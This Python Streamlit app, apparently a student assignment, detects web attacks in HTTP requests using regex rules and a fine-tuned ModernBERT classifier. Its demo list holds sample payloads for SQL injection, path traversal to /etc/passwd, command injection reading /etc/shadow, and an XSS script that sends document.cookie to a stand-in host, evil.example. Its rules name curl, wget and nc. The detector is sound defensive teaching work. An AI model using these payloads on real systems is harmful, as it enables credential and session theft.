#!/usr/bin/env python3
"""
Assignment 3: Web Attack Detection (Fine-Tuned ModernBERT-base)

Hybrid: heuristic rule flags + fine-tuned ModernBERT-base binary classification score.
Purpose: Classify HTTP requests/payloads as Benign or Malicious.
Safety: Human-in-the-loop review required; model output is not proof of compromise.
"""

import re
from urllib.parse import unquote

import streamlit as st
import torch
import torch.nn.functional as F
from transformers import AutoModelForSequenceClassification, AutoTokenizer

PATCH_VERSION = "Patch v1"
MODEL_NAME = "francisjump/web-attack-detection_finetuned_model_2.0"
STUDENT_ID = '21343455'

MODEL_CONFIG = {
    "max_length": 128,  # Match the max_length used during fine-tuning
    "num_labels": 2,
    "low_cpu_mem_usage": False,
}

LABEL_MAP = {
    0: "Benign",
    1: "Malicious",
}

DEMO_REQUESTS = [
    "GET /api/v1/courses?dept=ISOM&term=2026Fall HTTP/1.1",
    "GET /products?id=105' UNION SELECT username, password FROM users-- HTTP/1.1",
    "POST /comments HTTP/1.1 | body=<script>fetch('https://evil.example/steal?c='+document.cookie)</script>",
    "GET /download?file=../../../../etc/passwd HTTP/1.1",
    "POST /ping HTTP/1.1 | host=8.8.8.8; cat /etc/shadow",
]



def rule_flags(payload: str) -> list[str]:
    """Deterministic heuristic checks for common web application attack signatures."""
    flags = []
    # Decode URL-encoded characters (%27, %3C, %2e%2e%2f) once for inspection
    decoded = unquote(payload)
    text = f"{payload}\n{decoded}"

    if re.search(r"(\b(union\s+select|select\s+.+\s+from|insert\s+into|drop\s+table|or\s+1\s*=\s*1)\b|--|/\*)", text, re.I):
        flags.append("sqli_pattern")
    if re.search(r"(<script\b|javascript:|onerror\s*=|onload\s*=|<iframe\b|document\.cookie)", text, re.I):
        flags.append("xss_pattern")
    if re.search(r"(\.\./|\.\.\\|/etc/passwd|windows/win\.ini)", text, re.I):
        flags.append("path_traversal_pattern")
    if re.search(r"(;|\|\||&&|\$\(|`)\s*(cat|ls|id|whoami|curl|wget|bash|sh|nc)\b", text, re.I):
        flags.append("command_injection_pattern")
    if re.search(r"(%00|\x00)", payload):
        flags.append("null_byte_injection")
    if len(payload) > 1000:
        flags.append("unusually_long_payload")

    return flags


@st.cache_resource
def load_model():
    """Load and cache the fine-tuned ModernBERT tokenizer and classifier on CPU.

    Returns:
        Tuple of (tokenizer, model) configured for evaluation.
    """
    device = torch.device("cpu")
    tokenizer = AutoTokenizer.from_pretrained(MODEL_NAME)
    model = AutoModelForSequenceClassification.from_pretrained(
        MODEL_NAME,
        num_labels=MODEL_CONFIG["num_labels"],
        low_cpu_mem_usage=MODEL_CONFIG["low_cpu_mem_usage"],
    )
    model.to(device)
    model.eval()
    return tokenizer, model


def model_score(text: str, tokenizer, model) -> tuple[str, float]:
    """Predict whether an HTTP request or log entry is Benign or Malicious.

    Args:
        text: Cleaned HTTP request or log-like text.
        tokenizer: Loaded Hugging Face tokenizer.
        model: Loaded fine-tuned sequence classification model.

    Returns:
        Tuple of (predicted_label, confidence_probability).
    """
    inputs = tokenizer(text, return_tensors="pt", truncation=True, max_length=MODEL_CONFIG["max_length"], padding=True)
    with torch.no_grad():
        logits = model(**inputs).logits
        probs = F.softmax(logits, dim=-1)[0]
    pred_id = int(torch.argmax(probs).item())
    label = LABEL_MAP.get(pred_id, "Unknown")
    return label, float(probs[pred_id].item())


def main():
    """Render the Streamlit web-attack detection interface and run hybrid analysis."""
    print(f"Application version: {PATCH_VERSION}")
    st.set_page_config(page_title="Web Attack Detection — Fine-Tuned ModernBERT-base", layout="centered")
    st.title("Web Attack Detection — Fine-Tuned ModernBERT-base")
    st.markdown(f"Student ID: {STUDENT_ID}")
    st.info("Note: This application is a teaching prototype, not a production security control.")

    examples = ["(type or paste your own request)"] + DEMO_REQUESTS
    pick = st.selectbox("Example HTTP Request / Payload", examples)
    default = "" if pick.startswith("(type") else pick
    payload = st.text_area("HTTP Request / Log-like Text", value=default, height=110)
    use_model = st.checkbox("Also run ModernBERT-base score", value=True)

    if st.button("Analyze", type="primary"):
        user_input = payload.strip()
        if not user_input:
            st.warning("Enter an HTTP request or payload first.")
            return
        if len(user_input) > 4000:
            st.caption(
                f"Input is {len(user_input):,} characters; long text is safely truncated to "
                f"{MODEL_CONFIG['max_length']} tokens for model scoring."
            )
        
        flags = rule_flags(payload.strip())
        st.subheader("Rule flags")
        st.write(flags if flags else ["none"])
        tip = "review carefully" if flags else "no rule flags"
        st.write(f"**Tip:** {tip}")

        if use_model:
            try:
                with st.spinner("Loading model / scoring…"):
                    tokenizer, model = load_model()
                    label, conf = model_score(payload.strip(), tokenizer, model)
                st.subheader("Model score")
                if label == "Malicious":
                    st.error(f"**Prediction:** {label} ({conf * 100:.2f}% confidence) — Escalate for human security review.")
                else:
                    st.success(f"**Prediction:** {label} ({conf * 100:.2f}% confidence) — Appears benign, subject to standard monitoring.")
            except Exception as exc:
                st.error(f"Model loading or inference failed: {exc}")
            finally:
                st.info("The process is completed.")

if __name__ == "__main__":
    main()
